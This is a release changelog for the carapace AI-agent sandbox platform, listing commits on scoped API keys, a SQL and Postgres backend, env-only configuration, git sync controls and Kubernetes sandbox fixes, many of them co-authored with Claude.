  ([`5a1b2cc`](https://github.com/thiesgerken/carapace/commit/5a1b2cc1f2a90dabbe360d4c1118f1fe6605b0a3))

### 🐛 Bug Fixes


- 🐛 fix: persist sandbox git identity across pod restarts
  ([`5a1b2cc`](https://github.com/thiesgerken/carapace/commit/5a1b2cc1f2a90dabbe360d4c1118f1fe6605b0a3))

- 🐛 fix: persist sandbox git identity across pod restarts
  ([`d8f669e`](https://github.com/thiesgerken/carapace/commit/d8f669eea4d90b1bb9e0eebfba7c800ace6a67a4))

  Git identity was set via `git config --global`, writing to `~/.gitconfig` on the ephemeral container rootfs. Only `/workspace` and `/tmp` are on the persistent PVC, so suspend/resume (StatefulSet scale 0→1 → fresh pod) wiped the identity while the cloned repo survived. `clone_knowledge_repo` early-returned when the repo was already present, so identity was never re-applied — the agent's first commit failed with an unknown author and it had to set identity by hand.

  Write identity as repo-local config (`/workspace/.git/config`), which lives on the PVC and survives pod recreation. Also re-apply identity + commit-msg hook even when the repo already exists, migrating sessions cloned under the old global scheme.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

## v0.141.0 (2026-06-14)


### ✨ Features


- ✨Merge pull request #222 from thiesgerken/worktree-api-keys
  ([`89fa0e6`](https://github.com/thiesgerken/carapace/commit/89fa0e62a60f7c261e6b7ca1720e2fbbb790d681))

- ✨ feat: user-managed scoped API keys
  ([`89fa0e6`](https://github.com/thiesgerken/carapace/commit/89fa0e62a60f7c261e6b7ca1720e2fbbb790d681))

- ✨ feat: API-key auth for the CLI client
  ([`d306d63`](https://github.com/thiesgerken/carapace/commit/d306d632c170e754e802e31cb767c7d2155e79be))

  Add --api-key / CARAPACE_API_KEY to `carapace chat`. When set, the CLI uses Authorization: Bearer for REST and the ?api_key= query param for the chat WebSocket, skipping username/password login. Key needs the sessions scope. Username/password login stays as the fallback.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- ✨ feat: user-managed scoped API keys
  ([`7be7b72`](https://github.com/thiesgerken/carapace/commit/7be7b723a714ae63f441b4a567fcabdf97461d06))

  Add long-lived API keys that users self-manage in the web UI. A key acts as its owning user but its scopes narrow access (read/write per route group: sessions, jobs, preferences, notifications, history, admin).

  - Opaque tokens (ck_<prefix>.<body>), sha256-hashed at rest, prefix-indexed
    lookup, shown once. New api_keys table + alembic 0003.
  - ApiKeyStore + Scope/Access/ApiKeyGrant. Bounded by owner: dies on user
    disable/delete, survives password change, admin grant stripped live on
    demotion.
  - Auth resolves cookie OR Authorization: Bearer; require(scope, access)
    dependency gates every /api route. Bearer also works on the chat WS via
    ?api_key= (sessions:write). Sandbox API untouched.
  - Cookie-only key management endpoints (POST/GET/DELETE /api/keys) — a key
    cannot mint or list keys.
  - Frontend: API Keys settings tab with per-scope read/write toggles, admin
    scope only for admins, secret shown once with copy box. en/de i18n.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### 🐛 Bug Fixes


- 🐛 fix: hide stale admin scope in API key listing
  ([`52824c1`](https://github.com/thiesgerken/carapace/commit/52824c10e6870f8c989e984a4b1c07b5cfc274d5))

  Cursor: GET /api/keys showed stored scopes verbatim, so a demoted owner

  still saw admin:* even though validate_key strips those grants. list_keys now drops admin scopes when the owner lacks the admin role, matching the effective grants used at auth time.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix: WS cookie fall-through, FK-owned API keys, CLI auth guards
  ([`8a632e5`](https://github.com/thiesgerken/carapace/commit/8a632e5969fef79f9f6547dc3267e24eb84488bb))

  PR review follow-ups:
  - WS auth now falls through a stale/invalid session cookie to the api_key
    query param (matched REST's cookie→Bearer fall-through); a valid key in
    the URL was being rejected when the browser still sent an old cookie.
  - api_keys.user is now a FK to users.username with ON DELETE CASCADE, so
    the DB drops a user's keys on delete; removed the manual delete in
    delete_user.
  - CLI: add --key alias and reject --api-key combined with --user/--password.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix: surface expired API keys and history-scope needs in CLI
  ([`ccb4ae4`](https://github.com/thiesgerken/carapace/commit/ccb4ae41bc141921983e8e000cb10be66efc624b))

  Cursor Bugbot follow-ups on 300d011:
  - list view now badges expired keys instead of showing them as active
  - chat --history replay warns when the key lacks history:read, and the
    --api-key help notes the extra scope

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

- 🐛 fix: delete API keys when their owning user is deleted
  ([`300d011`](https://github.com/thiesgerken/carapace/commit/300d0110d1a7e494d986c1ead8e2ec7175f44735))

  Cursor Bugbot: a recreated user with the same username would inherit the deleted account's still-hashed API keys. Hard-delete keys on user removal.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### 🔧 Configuration


- 🔧 chore: enforce 4-space message catalogs via prek
  ([`7ec25f5`](https://github.com/thiesgerken/carapace/commit/7ec25f59bb6e9c5977f835cd57498d7a32824307))

  pretty-format-json with --no-ensure-ascii keeps indentation consistent while preserving literal UTF-8 (umlauts, ellipses), so the catalogs can't silently reflow to 2-space again.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

### Other


- 🎨 style: restore 4-space indent in message catalogs
  ([`5c83041`](https://github.com/thiesgerken/carapace/commit/5c83041712275f8070d82393298d384f5bb29a0e))

  Earlier api-keys work rewrote en/de.json at 2-space, bloating the PR diff. Reindent to the repo's 4-space (umlauts/ellipses kept literal) so the diff shows only the apiKeys additions.

  Co-Authored-By: Claude Opus 4.8 <noreply@anthropic.com>

## v0.140.6 (2026-06-12)


### Other


- Merge pull request #220 from thiesgerken/renovate/all-routine-dependencies
  ([`a8331ad`](https://github.com/thiesgerken/carapace/commit/a8331ad06fa08fb3169ff97b8bd27e805732cd67))

- Merge pull request #221 from thiesgerken/renovate/alpine-3.x
  ([`7e1eb13`](https://github.com/thiesgerken/carapace/commit/7e1eb138e206f90bcb0a7975d528dd9abbfce18d))

### ⬆️ Dependencies


- ⬆️ chore: upgrade all routine dependency updates
  ([`a8331ad`](https://github.com/thiesgerken/carapace/commit/a8331ad06fa08fb3169ff97b8bd27e805732cd67))

- ⬆️ chore: upgrade all routine dependency updates
  ([`90ee923`](https://github.com/thiesgerken/carapace/commit/90ee923467d77f5602aaa07a64c8463ba5c28efd))

- ⬆️ chore: upgrade alpine Docker tag to v3.24
  ([`7e1eb13`](https://github.com/thiesgerken/carapace/commit/7e1eb138e206f90bcb0a7975d528dd9abbfce18d))

- ⬆️ chore: upgrade alpine Docker tag to v3.24
  ([`c1618af`](https://github.com/thiesgerken/carapace/commit/c1618af541e84d0f64b551da62f974bae65ead31))

## v0.140.5 (2026-06-10)


### 🐛 Bug Fixes


- 🐛 fix: grant pods/log RBAC so sandbox readiness wait works
  ([`6731cbf`](https://github.com/thiesgerken/carapace/commit/6731cbf8fa544aaca25a314a05a85778cc32f6e4))

  The server ServiceAccount could get pods and pods/exec but not the pods/log subresource, so every logs() call 403'd. wait_for_ready scrapes container logs for the ready marker and thus never matched, burning the full 180s timeout on every sandbox create/resume/claim before silently proceeding — the multi-minute startup users observed.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

## v0.140.4 (2026-06-10)


### 🐛 Bug Fixes


- 🐛 force release
  ([`d7e9341`](https://github.com/thiesgerken/carapace/commit/d7e934122b4f982916dc60493ef6763d5174719a))

### Other


- 🩺 debug: log logs() kr8s failures at debug level
  ([`2475c17`](https://github.com/thiesgerken/carapace/commit/2475c17c8734ace363736f1f1fdc36447e292e76))

  Keep the get-vs-stream split and exact exception repr, but emit at debug so it's quiet by default; enable via CARAPACE_LOG_LEVEL=debug when diagnosing the wait_for_ready stall.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- 🩺 debug: surface exact kr8s error in logs(), split get vs stream
  ([`ad787e5`](https://github.com/thiesgerken/carapace/commit/ad787e591042e86f6fcafcb61e6216bca5e6a578))

  logs() returned the "(pod not found or logs unavailable)" placeholder on a running StatefulSet pod, so wait_for_ready burned 180s. Promote the swallowed exception to a warning and split Pod.get from pod.logs so the next stall reveals which call fails and the exact kr8s error.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

## v0.140.3 (2026-06-10)


### Other


- 🩺 debug: instrument sandbox readiness wait + pin logs container
  ([`fc5d99e`](https://github.com/thiesgerken/carapace/commit/fc5d99e3ea5ea86f96d69760ff27ec535774d3ef))

  wait_for_ready burned the full 180s timeout on resumed StatefulSet pods even though the pod printed the ready marker quickly. logs() swallowed kr8s errors silently, hiding why the marker poll never matched.

  - logs(): pass container="sandbox" explicitly (kr8s container=None can
    resolve the default container oddly on a just-restarted pod) and log
    the kr8s exception at debug instead of swallowing it.
  - wait_for_ready(): include container id and the last log tail in the
    timeout warning to reveal whether logs() returned the error
    placeholder or real marker-less output.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- 📝 chore: update roadmap by removing obsolete workspace items
  ([`b9bfb72`](https://github.com/thiesgerken/carapace/commit/b9bfb7220adf4c0d08033cabdccaeaaf18923c2a))

### 🐛 Bug Fixes


- 🐛 fix: force-overwrite read-only file on credential write
  ([`e49d71c`](https://github.com/thiesgerken/carapace/commit/e49d71c83990ec195ca7d54888bef93f0857642e))

  Credential files are written mode 0400. A stale read-only token.txt surviving in the persisted /workspace (backend crash or pod eviction skips post-exec cleanup) made the next truncating redirect fail with "Permission denied". rm -f before redirect clears the leftover.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

## v0.140.2 (2026-06-07)


### 🐛 Bug Fixes


- 🐛 fix: avoid asyncio loop blockade
  ([`763f233`](https://github.com/thiesgerken/carapace/commit/763f233ba6acaf15a28a8642e1fae958a76e4a38))

- 🐛 fix: increase k8s idle timeout for sandboxes
  ([`aeb6c57`](https://github.com/thiesgerken/carapace/commit/aeb6c57d3766f63c01b4d7ca7975ae4f70124969))

## v0.140.1 (2026-06-07)


### Other


- Merge pull request #217 from thiesgerken/renovate/traefik-3.x
  ([`eab3eb6`](https://github.com/thiesgerken/carapace/commit/eab3eb60ad5ec99f8d9caf6f22c7211bbb90dff7))

### ⬆️ Dependencies


- ⬆️ chore: upgrade traefik Docker tag to v3.7
  ([`eab3eb6`](https://github.com/thiesgerken/carapace/commit/eab3eb60ad5ec99f8d9caf6f22c7211bbb90dff7))

- ⬆️ chore: upgrade traefik Docker tag to v3.7
  ([`92fe7cd`](https://github.com/thiesgerken/carapace/commit/92fe7cd1d886af3d63c2d210e19e539857e6c831))

## v0.140.0 (2026-06-07)


### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`6849bb1`](https://github.com/thiesgerken/carapace/commit/6849bb13b4182c06df860454ff5f49473f575be5))

## v0.139.0 (2026-06-07)


### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`ac08883`](https://github.com/thiesgerken/carapace/commit/ac08883a465a1345fb249ac9751b262c578efac5))

- rm comment
  ([`ba461b9`](https://github.com/thiesgerken/carapace/commit/ba461b997651126aff730ed0aa298a3fbc0a3b87))

- fix: load .env in carapace-migrate so it matches the server
  ([`123c0e2`](https://github.com/thiesgerken/carapace/commit/123c0e24967a2fe8aae2985a0f1c003a4d704e8b))

  carapace-migrate upgrade builds config from env only (no config.yaml), but never called load_dotenv() — so a local .env with CARAPACE_DATABASE_URL worked for the server yet migrate fell back to the default SQLite under ./data and could touch the wrong DB. Load dotenv in the Typer callback.

  Caught by Bugbot on #218.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- chore: drop configurable knowledge_dir, always <data_dir>/knowledges
  ([`bc27b73`](https://github.com/thiesgerken/carapace/commit/bc27b7359bb1454e1fecb72b2965b17588fb8fc2))

  The knowledge_dir knob had no users (neither k3s nor docker-compose set it) and a relative CARAPACE_KNOWLEDGE_DIR resolved against CWD, not the data root — a footgun Bugbot flagged on #218. Remove the field/env var and always derive <data_dir>/knowledges via the existing resolve_knowledge_repos_dir.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: read subsection env at build_config() time, not import
  ([`8d33e14`](https://github.com/thiesgerken/carapace/commit/8d33e14da21f50934d5b6b4f4f641c7cc33cfed0))

  Config's BaseSettings sections were single instances created at class-definition (import) time, so any CARAPACE_* env loaded afterward — including via load_dotenv() in the server module — was ignored. Use default_factory so each section re-reads its env prefix when a Config is built (after load_dotenv, at build_config() call).

  Caught by Bugbot on #218.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- postgres secrets
  ([`cc281a1`](https://github.com/thiesgerken/carapace/commit/cc281a1d7553b101d0a59d04e7ccd1a8ccdb2bad))

- chore: remove config.yaml; operator config is env-only
  ([`3cc44ba`](https://github.com/thiesgerken/carapace/commit/3cc44ba7898601d082a9a988d013b25105a48a59))

  config.yaml was nearly vestigial after agent/sessions moved to the DB. The one real coupling was that data_dir/knowledge_dir resolved relative to the config file's *location*. Replace that with explicit env vars and drop the file.

  - CARAPACE_DATA_DIR (abs, default ./data) is the data root; knowledge_dir
    derives as <data_dir>/knowledges (CARAPACE_KNOWLEDGE_DIR overrides)
  - env-back the last file-only sections: AuthConfig + NotificationsConfig become
    BaseSettings (CARAPACE_AUTH_*, CARAPACE_NOTIFICATIONS_*, nested via __), so
    cookie.secure / vapid_subject etc. stay settable
  - replace load_config/get_config_path/get_data_dir with build_config(); no file
    read, no empty-{} file creation
  - swap CARAPACE_CONFIG -> CARAPACE_DATA_DIR in compose + helm; update docs/tests

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- chore: remove YAML→SQL migration cruft
  ([`6662604`](https://github.com/thiesgerken/carapace/commit/6662604dacd643ace9815ee4566c039265ae23da))

  All deployments have migrated to the SQL backend, so the one-time migration scaffolding is now dead weight (and a footgun: an importer that can --purge live tables; a boot-time config.yaml rewrite).

  - delete the carapace-migrate import-yaml importer + its tests; keep upgrade
  - drop boot-time seed_from_config/is_seeded and the config.yaml strip machinery
  - a fresh DB now starts empty and boots on AgentConfig code defaults until an
    admin configures the catalog via the Platform UI
  - config.yaml stays as a thin optional operator file

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

### ✨ Features


- ✨ feat: env-only operator config (drop config.yaml)
  ([`06a51df`](https://github.com/thiesgerken/carapace/commit/06a51df251d908a32b11e11d039f86fe09aab815))

  Release marker for the config.yaml removal (PRs #216 + #219). The feature commits used Conventional-Commit text without a gitmoji, so the emoji-based semantic-release parser saw nothing releasable. This ✨ commit cuts the minor.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- ✨ feat: env-only operator config (drop config.yaml)
  ([`54819a8`](https://github.com/thiesgerken/carapace/commit/54819a87480364548da8733523d83ef45ec4b26e))

  Release marker for the config.yaml removal (PRs #216 + #219): those merged with Conventional-Commit text and no gitmoji, so the emoji-based semantic-release parser found nothing releasable and the version/docker/helm jobs were skipped.

  Also set commit_parser_options.ignore_merge_commits = false so future "✨Merge pull request …" commits drive the release on their own.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- ✨Merge pull request #219 from thiesgerken/chore/drop-config-yaml
  ([`26a47b9`](https://github.com/thiesgerken/carapace/commit/26a47b920782ec63a0c6f6c91273496824a7b74a))

- ✨ feat: remove config.yaml (env-only operator config)
  ([`26a47b9`](https://github.com/thiesgerken/carapace/commit/26a47b920782ec63a0c6f6c91273496824a7b74a))

- ✨Merge pull request #216 from thiesgerken/chore/remove-migration-cruft
  ([`1833981`](https://github.com/thiesgerken/carapace/commit/1833981a454afe845174b88bac3ceea0ec2c5924))

### 🐛 Bug Fixes


- 🐛 chore: remove YAML→SQL migration cruft
  ([`1833981`](https://github.com/thiesgerken/carapace/commit/1833981a454afe845174b88bac3ceea0ec2c5924))

## v0.138.3 (2026-06-06)


### 🐛 Bug Fixes


- 🐛 fix: decrease chunk sizes for k8s
  ([`1654bb1`](https://github.com/thiesgerken/carapace/commit/1654bb1ed83d9200ccd9404268711f64e5335d5c))

## v0.138.2 (2026-06-06)


### ⬆️ Dependencies


- ⬆️ fix: force release
  ([`c5c4d43`](https://github.com/thiesgerken/carapace/commit/c5c4d433d0ca4239b734b6ea667ef2b4598797b2))

### ✨ Features


- ✨Merge pull request #208 from thiesgerken/feature/git-sync-transparency
  ([`d226de6`](https://github.com/thiesgerken/carapace/commit/d226de686f01d862845393750b3fa7ca2b869304))

- ✨ feat: surface sandbox/knowledge git state in UI
  ([`d226de6`](https://github.com/thiesgerken/carapace/commit/d226de686f01d862845393750b3fa7ca2b869304))

### Other


- Merge remote-tracking branch 'refs/remotes/origin/feature/git-sync-transparency' into feature/git-sync-transparency
  ([`1a8b18c`](https://github.com/thiesgerken/carapace/commit/1a8b18cce775f677df028e64743c48453b2051fb))

- fix: delete warning no longer trusts stale cached sandbox status
  ([`c213f20`](https://github.com/thiesgerken/carapace/commit/c213f20cd0eeb87273b83ebbcdc5553fa45c85c0))

  The unpushed-commit delete guard only ran when the cached session-row snapshot showed running, but non-active rows can be stale (stopped in the list while actually running), skipping the warning. The backend status check is boot-safe (returns running=false / no counts when stopped), so query it directly for every delete instead of gating on the cached row.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- Merge branch 'main' into feature/git-sync-transparency
  ([`c0e2996`](https://github.com/thiesgerken/carapace/commit/c0e29964e6a97bf90459dafff4570ffc0a8ed36d))

- fix: address bugbot review (snapshot, push result, stale error, hidden panel)
  ([`79c4e9f`](https://github.com/thiesgerken/carapace/commit/79c4e9fa53563c7589c83829ea9fbe72c265fb48))

  - _running_container re-attaches via the lifecycle directly instead of
    self.ensure_session, which wrote a transient "pending" sandbox snapshot
    on a cold cache — a read-only git status no longer flips UI state or
    skips the delete unpushed-commit warning.
  - push_to_remote now returns success; push_for_user reports ok=false when
    the external push fails (it previously only logged), so the UI no longer
    shows a green confirmation for a failed push.
  - Clear a stale error outcome on the next successful status refresh.
  - Render the global git panel unless the remote is known-unconfigured, so a
    failed initial status fetch still shows the error and a refresh control.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: move git command output into status tooltip
  ([`9bf4486`](https://github.com/thiesgerken/carapace/commit/9bf4486890b0d50e5de9d4af50325680fd630c20))

  The raw pull/push/git output was dumped inline in the small panel, unformatted and cramped. Show only a short error label on failure; the full command output is now the tooltip on the status line ("Up to date" / ahead-behind counts), on success and failure alike.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: align ahead/behind counts and pull/push buttons
  ([`8d13ea9`](https://github.com/thiesgerken/carapace/commit/8d13ea969772d5694f023bab2de0a86b0b9b10da))

  The counts read ↑ahead ↓behind while the buttons read pull, push, so pull/push sat under the wrong counts. Reorder the counts to ↓behind ↑ahead (pull↔behind, push↔ahead) and color push amber to match the ahead count (pull already matches behind in sky).

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- feat: show account dot only when knowledge remote has changes to pull
  ([`98513ed`](https://github.com/thiesgerken/carapace/commit/98513edf4f5fded95857d134de1949317afb5442))

  Re-add the global git status dot on the account avatar, but render it only when the server repo is behind the remote (behind > 0), with a tooltip stating how many commits there are to pull.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: detect running sandbox for git status; drop account-menu dot
  ([`c25a786`](https://github.com/thiesgerken/carapace/commit/c25a786269e21a6f3e10ad9e526581b17fb38ffb))

  - sandbox_git_status reported "not running" for a running sandbox whose
    container wasn't in the in-memory _sessions cache (e.g. after a server
    restart). _running_container now also checks the runtime for an existing
    running sandbox and adopts it via ensure_session, which re-attaches
    without booting — matching how the snapshot detects "running".
  - Remove the status dot from the account avatar per request; the global
    git info + controls live solely in the account-menu popup.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- refactor: move global git into account menu + add tooltips
  ([`ff42259`](https://github.com/thiesgerken/carapace/commit/ff42259f2108bb27008e048c9ac8e06069f199b9))

  - Replace the always-visible global git panel in the sidebar footer with a
    small status dot on the account avatar (in sync / out of sync / busy) and
    the full pull/push panel inside the account menu popup. Keeps the sidebar
    uncluttered. Status is fetched once via a shared useGlobalGit hook.
  - Add explanatory tooltips to both the session (B1) and global (B2)
    controls: a hover description on the section label and per-button titles
    spelling out what pull/push do and to/from where.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: address bugbot review (sandbox boot, stale fetch, shift-skip)
  ([`ea8ed0c`](https://github.com/thiesgerken/carapace/commit/ea8ed0c246f8972a2ca62f3ffc5b4009744e7d82))

  - sandbox_git_status/unpushed_count no longer boot a stopped sandbox:
    add _running_container (checks is_running without ensure_session) and
    return running=False instead. Mirrors the delete flow. UI shows a
    "Sandbox not running" label and disables actions.
  - sandbox_git_status now reports fetched=False when git fetch fails, so a
    failed fetch can't masquerade as up-to-date with stale local behind.
  - Shift+click delete now skips the unpushed-commits warning too, matching
    the documented confirm-skip behavior (skipUnpushedWarning threaded from
    the sidebar through onDelete).

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- fix: keep pull/push result notice after refresh
  ([`99b0eb2`](https://github.com/thiesgerken/carapace/commit/99b0eb220535927589578e25f072759cb4870961))

  runAction set a success/denial notice then called refresh, which clears the notice on entry, so users never saw confirmation or denial text. Set the notice after refresh completes instead.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- Merge remote-tracking branch 'origin/main' into feature/git-sync-transparency
  ([`4df9603`](https://github.com/thiesgerken/carapace/commit/4df9603588179dcbcf4a9f0796066e18d5b33a03))

- fix: clear global git counts on status fetch error
  ([`e072d7c`](https://github.com/thiesgerken/carapace/commit/e072d7c1cf7e9f624768dec38e69047a932f1c35))

  GlobalGitControls left stale ahead/behind counts visible after a failed status fetch, misstating sync state and keeping pull/push enabled. Clear counts in the catch block so only the error notice shows.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- Merge remote-tracking branch 'origin/main' into feature/git-sync-transparency
  ([`90035d3`](https://github.com/thiesgerken/carapace/commit/90035d3f4c7623f2dc60cbdda6c15d887d7c4302))

  # Conflicts: #	tests/test_session_engine_usage.py

- fix: address bugbot review on git-sync PR
  ([`49330bb`](https://github.com/thiesgerken/carapace/commit/49330bb5403ff289acd9e6efc34c581428d55f7c))

  - Remove obsolete /pull slash-command test (command no longer exists);
    skill-cache invalidation now lives in KnowledgeGitRuntime.pull_for_user.
  - Global pull/push endpoints now report ok=false when no remote is
    configured (pull_for_user/push_for_user return (ok, message)); add
    push_for_user and a regression test.
  - git-sync UI: distinguish a status-fetch error from "no remote" via an
    explicit emptyLabel, so a failed fetch no longer shows the no-remote
    label alongside the error notice.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- feat: surface sandbox/knowledge git state in UI
  ([`35d90bc`](https://github.com/thiesgerken/carapace/commit/35d90bc009f01c35a64cd39068d4e97f5e157e0d))

  Replace the per-session /pull and /push slash commands with visible UI controls across the two git boundaries:

  - B1 (sandbox /workspace <-> backend repo): ahead/behind indicator plus
    pull/push in the chat inspector, run via _exec_in_container so they
    never appear as agent tool calls. Push stays sentinel-gated.
  - B2 (backend per-user repo <-> external remote): global ahead/behind
    indicator with pull/push in the sidebar footer, hidden when no remote
    is configured. Replaces the removed /pull /push slash commands.
  - Warn before deleting a session whose sandbox has unpushed commits
    (checked only when the sandbox is already running).

  Adds GitStore.remote_status, KnowledgeGitRuntime status/pull helpers, SandboxManager git methods, REST endpoints, and the git-sync frontend component with en/de strings.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

## v0.138.1 (2026-06-06)


### ⬆️ Dependencies


- ⬆️ chore: upgrade to pg18
  ([`f84b836`](https://github.com/thiesgerken/carapace/commit/f84b8365c42eb165eaf6ca6500dffeab89c25e2b))

## v0.138.0 (2026-06-06)


### ✨ Features


- ✨Merge pull request #212 from thiesgerken/feature/config-to-db
  ([`0e8a768`](https://github.com/thiesgerken/carapace/commit/0e8a768924da2bed73a0d3a42d193f2715fb4780))

- ✨ feat: move runtime platform config to the database
  ([`0e8a768`](https://github.com/thiesgerken/carapace/commit/0e8a768924da2bed73a0d3a42d193f2715fb4780))

- ✨ feat: make carapace.log_level / logfire_token env-configurable
  ([`4b2513d`](https://github.com/thiesgerken/carapace/commit/4b2513d06213f71397aa8e60f0629afc80bc2bf7))

  CarapaceConfig is now a BaseSettings (env_prefix CARAPACE_), so CARAPACE_LOG_LEVEL / CARAPACE_LOGFIRE_TOKEN actually take effect — the Helm chart already injected CARAPACE_LOG_LEVEL but the plain-model backend silently ignored it. env wins over any value still in config.yaml's `carapace:` section, so the section (and the whole file) can be dropped.

  - docker-compose: pass CARAPACE_LOG_LEVEL through.
  - docs: note the env path + that the section is optional.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- ✨ feat: strip DB-managed sections from config.yaml after seeding
  ([`6403e13`](https://github.com/thiesgerken/carapace/commit/6403e1348c6400e71f373d14123d469f6e5d611e))

  After the one-time seed, remove the now DB-authoritative agent/sessions sections from config.yaml so an admin editing them on disk can't silently no-op. Keeps a single stable backup (config.yaml.pre-db-migration.bak) — fixed name, no timestamped-.bak pileup — and prepends a note explaining the move. Idempotent: never overwrites an existing backup, runs only when the seed actually seeds.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- ✨ feat: move runtime platform config to the database
  ([`36c4060`](https://github.com/thiesgerken/carapace/commit/36c4060a8bebdfbf927b55c3fe41e43f1fcb7d1e))

  Model catalog and scalar agent/sessions settings now live in `models` + `platform_settings` tables instead of config.yaml. The admin Platform UI persists to the DB in a transaction; the config.yaml read-modify-write (and its .bak pileup) is gone. config_writable is always true.

  - New PlatformSettingsStore: catalog CRUD, section upsert, idempotent
    seed_from_config, agent/sessions assembly + Config overlay.
  - Lifespan seeds once from config.yaml on first boot, then overlays so the
    in-memory Config reflects the DB. agent/sessions YAML sections become
    seed-only; operator/bootstrap config stays env/file.
  - Alembic 0002 (models + platform_settings); JSONB on Postgres.
  - Relocated secret_to_dict/model_entry_to_dict to models/config.py.
  - Docs: chart README + kubernetes.md note the DB-backed seed-once behavior.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

### Other


- Merge remote-tracking branch 'origin/main' into feature/config-to-db
  ([`bbf196e`](https://github.com/thiesgerken/carapace/commit/bbf196e6c6ce7f02c00a929f95093440a8b85e32))

### 🐛 Bug Fixes


- 🐛 fix: harden platform seed against races + retry config strip
  ([`1967cfc`](https://github.com/thiesgerken/carapace/commit/1967cfc337d6b2af5302da76f72b3d5db74e69ac))

  Address Bugbot findings on #212:

  - Concurrent seed: seed_from_config now catches IntegrityError from a
    racing winner and returns False (DB is populated either way) instead of
    aborting lifespan startup. Add is_seeded().
  - config.yaml strip: run every boot when the DB is seeded (idempotent
    no-op when the sections are absent) instead of only on the boot that
    seeded, so a strip that failed once is retried. This also closes the
    "empty catalog revives YAML" path — post-seed config.yaml has no agent
    section, so the assemble fallback can only yield defaults.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

- 🐛 fix: dedup duplicate model ids before persisting catalog
  ([`46838d0`](https://github.com/thiesgerken/carapace/commit/46838d0aed0a36f6f073aba727d2ef59dc5ae2d4))

  A config (or admin save) listing the same model_id twice was valid before (last wins via agent_available_model_entries) but the per-entry insert into the models table PK-conflicted on seed/save. Collapse by model_id first.

  Co-Authored-By: Claude Opus 4.8 (1M context) <noreply@anthropic.com>

## v0.137.1 (2026-06-06)


### Other


- Merge pull request #213 from thiesgerken/renovate/pin-dependencies
  ([`431085d`](https://github.com/thiesgerken/carapace/commit/431085d8d7e237b0227517c75c459ccf91ad7a5c))

- Merge pull request #214 from thiesgerken/renovate/docker.io-library-postgres-18.x
  ([`b046341`](https://github.com/thiesgerken/carapace/commit/b046341324ebedb11a918e585ac90d314dd1969e))

### ⬆️ Dependencies


- ⬆️ chore: Pin dependencies
  ([`431085d`](https://github.com/thiesgerken/carapace/commit/431085d8d7e237b0227517c75c459ccf91ad7a5c))

- ⬆️ chore: Pin dependencies
  ([`de8592e`](https://github.com/thiesgerken/carapace/commit/de8592e7495261d798948b06cf3ef97b9c5deb40))

- ⬆️ chore: upgrade docker.io/library/postgres Docker tag to v18
  ([`b046341`](https://github.com/thiesgerken/carapace/commit/b046341324ebedb11a918e585ac90d314dd1969e))

- ⬆️ chore: upgrade docker.io/library/postgres Docker tag to v18
  ([`84c4d15`](https://github.com/thiesgerken/carapace/commit/84c4d1537071ae98af26cd4198106f0e1b4d1490))

## v0.137.0 (2026-06-06)


### ✨ Features


- ✨Merge pull request #209 from thiesgerken/feature/sql-backend
  ([`4d6004f`](https://github.com/thiesgerken/carapace/commit/4d6004fc1670106b5b2bf02c65535d63940ae7d6))

- ✨ feat: SQL backend (SQLAlchemy 2.0 + Alembic)
  ([`4d6004f`](https://github.com/thiesgerken/carapace/commit/4d6004fc1670106b5b2bf02c65535d63940ae7d6))

- ✨ feat(helm): bundled Postgres + DB backend options + migration docs
  ([`3f1221d`](https://github.com/thiesgerken/carapace/commit/3f1221d61703faa18af5ae3f85f9b15e7b207c73))

  The chart had no database resources after the SQL-backend switch. Add:
  - Bundled in-cluster PostgreSQL (Deployment + Service + PVC + Secret),
    enabled by default. Password auto-generates into the <release>-postgres
    Secret and is reused across upgrades via lookup; overridable via
    postgres.auth.password / existingSecret.
  - database.url for an external DB; SQLite-on-data-PVC fallback when
    postgres is disabled and no url is set. Server wires CARAPACE_DATABASE_URL
    via carapace.databaseUrlEnv helper.
